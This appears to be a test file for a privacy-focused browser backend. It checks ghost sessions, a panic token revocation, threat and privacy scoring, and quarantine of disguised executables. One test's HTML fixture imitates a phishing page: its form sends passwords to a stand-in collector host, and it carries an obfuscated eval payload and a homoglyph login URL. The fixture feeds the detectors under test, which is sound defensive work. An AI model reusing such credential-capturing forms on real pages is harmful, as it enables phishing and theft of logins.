import test from 'node:test';
import assert from 'node:assert/strict';
import http from 'node:http';
import { WebSocket } from 'ws';
import { createRoohBrowserBackend } from '../../services/api/createApiApp.ts';
import {
  analyzePrivacyLens,
  analyzeThreatRadar,
  inspectDownloadBuffer,
  sanitizePrivacyUrl,
} from '../../services/security/privacyThreatAnalyzer.ts';

test('M1 Security: ROOH GHOST enforces TTL <= 30m and rejects Mask binding and Time Machine snapshots', async () => {
  const bundle = createRoohBrowserBackend({ dbPath: ':memory:', sessionSecret: 'sec-test-m1' });
  const reg = bundle.identity.registerUser({ username: 'ghost_tester', password: 'StrongPassword123!' });
  const mask = bundle.continuity.createMask({ userId: reg.user.id, label: 'Work Persona' });

  await assert.rejects(
    () =>
      bundle.sessionManager.createSession({
        user: reg.user,
        device: reg.device,
        routingMode: 'privacy',
        isGhost: true,
        maskId: mask.id,
      }),
    /cannot be bound to Ghost, Clean Room/i
  );

  const ghost = await bundle.sessionManager.createSession({
    user: reg.user,
    device: reg.device,
    routingMode: 'privacy',
    isGhost: true,
    ttlMinutes: 120,
  });

  const deltaMin = (Date.parse(ghost.expiresAt) - Date.parse(ghost.createdAt)) / 60_000;
  assert.ok(deltaMin <= 30.1, `Ghost session TTL must be capped at 30m, got ${deltaMin}`);
  assert.equal(ghost.isGhost, true);

  assert.throws(
    () =>
      bundle.continuity.saveTimeMachineSnapshot({
        userId: reg.user.id,
        sessionId: ghost.id,
        isGhost: true,
        page: {
          title: 'Secret',
          url: 'https://example.com',
          finalUrl: 'https://example.com',
          statusCode: 200,
          contentType: 'text/html',
          summary: 'Secret',
          headings: [],
          paragraphs: [],
          links: [],
          loadedAt: new Date().toISOString(),
        },
      }),
    /disabled inside Ghost and Clean Room/i
  );
  bundle.db.close();
});

test('M1 Security: ROOH PANIC terminates active sessions, purges ephemeral state, revokes devices & Bearer tokens', async () => {
  const bundle = createRoohBrowserBackend({ dbPath: ':memory:', sessionSecret: 'sec-panic-test' });
  const server = http.createServer(bundle.app);
  bundle.sessionGateway.attachToServer(server);
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
  const addr = server.address();
  assert.ok(addr && typeof addr === 'object');
  const baseUrl = `http://127.0.0.1:${addr.port}`;
  const wsBaseUrl = `ws://127.0.0.1:${addr.port}`;

  try {
    const regRes = await fetch(`${baseUrl}/api/v1/auth/register`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ username: 'panic_user', password: 'PanicPassword99!' }),
    });
    const reg = (await regRes.json()) as { accessToken: string; user: { id: string } };
    const headers = { 'Content-Type': 'application/json', Authorization: `Bearer ${reg.accessToken}` };

    const sessRes = await fetch(`${baseUrl}/api/v1/sessions`, {
      method: 'POST',
      headers,
      body: JSON.stringify({ routingMode: 'privacy' }),
    });
    assert.equal(sessRes.status, 201);
    const { session } = (await sessRes.json()) as { session: { id: string } };

    // Create a Bridge handoff & Quarantined item that Panic must purge/revoke
    await fetch(`${baseUrl}/api/v1/v2/bridge/handoffs`, {
      method: 'POST',
      headers,
      body: JSON.stringify({ sessionId: session.id, activeUrl: 'https://example.com' }),
    });
    await fetch(`${baseUrl}/api/v1/v2/downloads/quarantine`, {
      method: 'POST',
      headers,
      body: JSON.stringify({
        sessionId: session.id,
        filename: 'report.pdf',
        declaredMime: 'application/pdf',
        sampleBytesBase64: Buffer.from('%PDF-1.7 test').toString('base64'),
      }),
    });

    const ticketRes = await fetch(`${baseUrl}/api/v1/sessions/${session.id}/connect-ticket`, {
      method: 'POST',
      headers,
    });
    const { wsPath } = (await ticketRes.json()) as { wsPath: string };
    const ws = new WebSocket(`${wsBaseUrl}${wsPath}`);
    await new Promise<void>((resolve) => ws.once('open', () => resolve()));

    const closedPromise = new Promise<number>((resolve) => ws.once('close', (code) => resolve(code)));

    const panicRes = await fetch(`${baseUrl}/api/v1/guard/panic`, {
      method: 'POST',
      headers,
      body: JSON.stringify({ revokeAllTokens: true, revokeAllDevices: true, purgeSavedData: true }),
    });
    assert.equal(panicRes.status, 200);
    const panicJson = (await panicRes.json()) as {
      panicked: boolean;
      terminatedSessions: number;
      revokedHandoffs: number;
      purgedQuarantine: number;
      revokedDevicesCount: number;
      tokensRevoked: boolean;
    };
    assert.equal(panicJson.panicked, true);
    assert.equal(panicJson.terminatedSessions, 1);
    assert.equal(panicJson.revokedHandoffs, 1);
    assert.equal(panicJson.purgedQuarantine, 1);
    assert.ok(panicJson.revokedDevicesCount >= 1);
    assert.equal(panicJson.tokensRevoked, true);

    assert.equal(await closedPromise, 4003);

    // Caller token MUST now fail with 401
    const afterRes = await fetch(`${baseUrl}/api/v1/guard/status`, { headers });
    assert.equal(afterRes.status, 401);
  } finally {
    await new Promise<void>((resolve) => server.close(() => resolve()));
    bundle.db.close();
  }
});

test('M2 Security: Privacy Lens grading, Threat Radar scoring, and Download Vault binary signature blocking', () => {
  const html = `
    <html>
      <head>
        <script src="https://www.googletagmanager.com/gtag/js?id=G-123"></script>
        <script src="https://connect.facebook.net/en_US/fbevents.js"></script>
        <script>
          const c = document.createElement('canvas').toDataURL();
          eval(atob('YWxlcnQoMSk='));
        </script>
      </head>
      <body>
        <img src="https://ads.doubleclick.net/pixel" width="1" height="1" />
        <form action="https://evil-collector.xyz/capture" method="POST">
          <input type="password" name="pw" />
        </form>
        <a href="https://downloads.evil-collector.xyz/installer.exe">Download</a>
      </body>
    </html>
  `;

  const lens = analyzePrivacyLens(html, 'http://xn--paypl-login-8qa.tk/signin', true);
  assert.ok(['D', 'F'].includes(lens.grade), `Expected poor privacy grade, got ${lens.grade}`);
  assert.ok(lens.trackersDetected.length >= 2);
  assert.ok(lens.fingerprintingApis.some((a) => a.includes('Canvas')));
  assert.ok(lens.trackingPixelsCount >= 1);

  const radar = analyzeThreatRadar('http://xn--paypl-login-8qa.tk/login', html, 'text/html');
  assert.ok(['high', 'critical'].includes(radar.riskLevel));
  assert.ok(radar.score >= 70);
  assert.equal(radar.blockedRecommended, true);
  assert.ok(radar.findings.some((f) => f.category === 'IDN Homoglyph'));
  assert.ok(radar.findings.some((f) => f.category === 'Insecure Credential Form'));

  // Disguised Windows PE/MZ executable claiming to be an image/png
  const mzBuffer = Buffer.from([0x4d, 0x5a, 0x90, 0x00, 0x03, 0x00, 0x00, 0x00]);
  const mzCheck = inspectDownloadBuffer({
    filename: 'holiday-photo.png',
    declaredMime: 'image/png',
    bytes: mzBuffer,
  });
  assert.equal(mzCheck.riskLevel, 'malicious');
  assert.equal(mzCheck.detectedMime, 'application/x-dosexec');

  // Disguised ELF executable
  const elfBuffer = Buffer.from([0x7f, 0x45, 0x4c, 0x46, 0x02, 0x01, 0x01, 0x00]);
  const elfCheck = inspectDownloadBuffer({
    filename: 'readme.txt',
    declaredMime: 'text/plain',
    bytes: elfBuffer,
  });
  assert.equal(elfCheck.riskLevel, 'malicious');
  assert.equal(elfCheck.detectedMime, 'application/x-executable');

  // Clean PNG sample passes as safe
  const pngBuffer = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]);
  const pngCheck = inspectDownloadBuffer({
    filename: 'clean-avatar.png',
    declaredMime: 'image/png',
    bytes: pngBuffer,
  });
  assert.equal(pngCheck.riskLevel, 'safe');
  assert.equal(pngCheck.detectedMime, 'image/png');
});

test('M2 Download Vault API refuses releasing malicious quarantined payloads', () => {
  const bundle = createRoohBrowserBackend({ dbPath: ':memory:', sessionSecret: 'sec-dq' });
  const reg = bundle.identity.registerUser({ username: 'vault_user', password: 'StrongPassword123!' });

  const item = bundle.downloadVault.quarantineDownload({
    userId: reg.user.id,
    sessionId: 'sess_fake',
    filename: 'payload.png',
    declaredMime: 'image/png',
    sampleBytesBase64: Buffer.from([0x4d, 0x5a, 0x90, 0x00]).toString('base64'),
  });
  assert.equal(item.riskLevel, 'malicious');
  assert.equal(item.status, 'rejected');

  assert.throws(
    () => bundle.downloadVault.resolveItem(reg.user.id, item.id, 'approve'),
    /Malicious items.*cannot be released/i
  );
  bundle.db.close();
});

test('M3 Security: Route Control strips tracking params & rejects removed Tor routing mode', async () => {
  const stripped = sanitizePrivacyUrl(
    'https://example.org/article?id=42&utm_source=newsletter&fbclid=xyz999&gclid=abc'
  );
  assert.equal(stripped.strippedParams, 3);
  assert.equal(stripped.url, 'https://example.org/article?id=42');

  const bundle = createRoohBrowserBackend({ dbPath: ':memory:', sessionSecret: 'sec-tor-rejected' });

  try {
    const reg = bundle.identity.registerUser({ username: 'tor_user', password: 'TorPassword123!' });
    await assert.rejects(
      () =>
        bundle.sessionManager.createSession({
          user: reg.user,
          device: reg.device,
          routingMode: 'tor' as any,
        }),
      /Tor browser mode has been removed/i
    );
  } finally {
    bundle.db.close();
  }
});

test('M3 Security: Clean Room blocks Download Vault API & Mask isolates domain cookies', async () => {
  const bundle = createRoohBrowserBackend({ dbPath: ':memory:', sessionSecret: 'sec-clean-mask' });
  const server = http.createServer(bundle.app);
  bundle.sessionGateway.attachToServer(server);
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
  const addr = server.address();
  assert.ok(addr && typeof addr === 'object');
  const baseUrl = `http://127.0.0.1:${addr.port}`;

  try {
    const reg = bundle.identity.registerUser({ username: 'mask_user', password: 'MaskPassword123!' });
    const headers = { 'Content-Type': 'application/json', Authorization: `Bearer ${reg.accessToken}` };

    // Clean Room session rejects download quarantine initiation
    const crRes = await fetch(`${baseUrl}/api/v1/sessions`, {
      method: 'POST',
      headers,
      body: JSON.stringify({ routingMode: 'privacy', isCleanRoom: true }),
    });
    const { session: crSess } = (await crRes.json()) as { session: { id: string } };
    const dlRes = await fetch(`${baseUrl}/api/v1/v2/downloads/quarantine`, {
      method: 'POST',
      headers,
      body: JSON.stringify({
        sessionId: crSess.id,
        filename: 'doc.pdf',
        declaredMime: 'application/pdf',
        sizeBytes: 1024,
      }),
    });
    assert.equal(dlRes.status, 403);

    // Mask domain scoping isolates cookie headers by hostname
    const mask = bundle.continuity.createMask({
      userId: reg.user.id,
      label: 'News Persona',
      domainScope: 'news.example.org',
      userAgentProfile: 'firefox-windows',
    });
    bundle.continuity.storeMaskCookiesFromHeaders(reg.user.id, mask.id, 'news.example.org', [
      'session_pref=dark; HttpOnly; Secure',
    ]);
    assert.equal(
      bundle.continuity.getMaskCookieHeader(reg.user.id, mask.id, 'news.example.org'),
      'news.example.org:session_pref=dark'
    );
    assert.equal(
      bundle.continuity.getMaskCookieHeader(reg.user.id, mask.id, 'other-domain.org'),
      ''
    );
  } finally {
    await new Promise<void>((resolve) => server.close(() => resolve()));
    bundle.db.close();
  }
});

test('M4 Security: ROOH INTELLIGENCE enforces explicitConsent=true and blocks rooh:// pages', async () => {
  const bundle = createRoohBrowserBackend({ dbPath: ':memory:', sessionSecret: 'sec-ai-consent' });
  const server = http.createServer(bundle.app);
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
  const addr = server.address();
  assert.ok(addr && typeof addr === 'object');
  const baseUrl = `http://127.0.0.1:${addr.port}`;

  try {
    const reg = bundle.identity.registerUser({ username: 'ai_user', password: 'AiPassword123!' });
    const headers = { 'Content-Type': 'application/json', Authorization: `Bearer ${reg.accessToken}` };

    const denied = await fetch(`${baseUrl}/api/v1/intelligence/analyze`, {
      method: 'POST',
      headers,
      body: JSON.stringify({
        explicitConsent: false,
        url: 'https://example.com',
        title: 'Example',
        textContent: 'Public example content',
      }),
    });
    assert.equal(denied.status, 403);

    const internalDenied = await fetch(`${baseUrl}/api/v1/intelligence/analyze`, {
      method: 'POST',
      headers,
      body: JSON.stringify({
        explicitConsent: true,
        url: 'rooh://home',
        title: 'Internal',
        textContent: 'Internal gateway text',
      }),
    });
    assert.equal(internalDenied.status, 400);
  } finally {
    await new Promise<void>((resolve) => server.close(() => resolve()));
    bundle.db.close();
  }
});
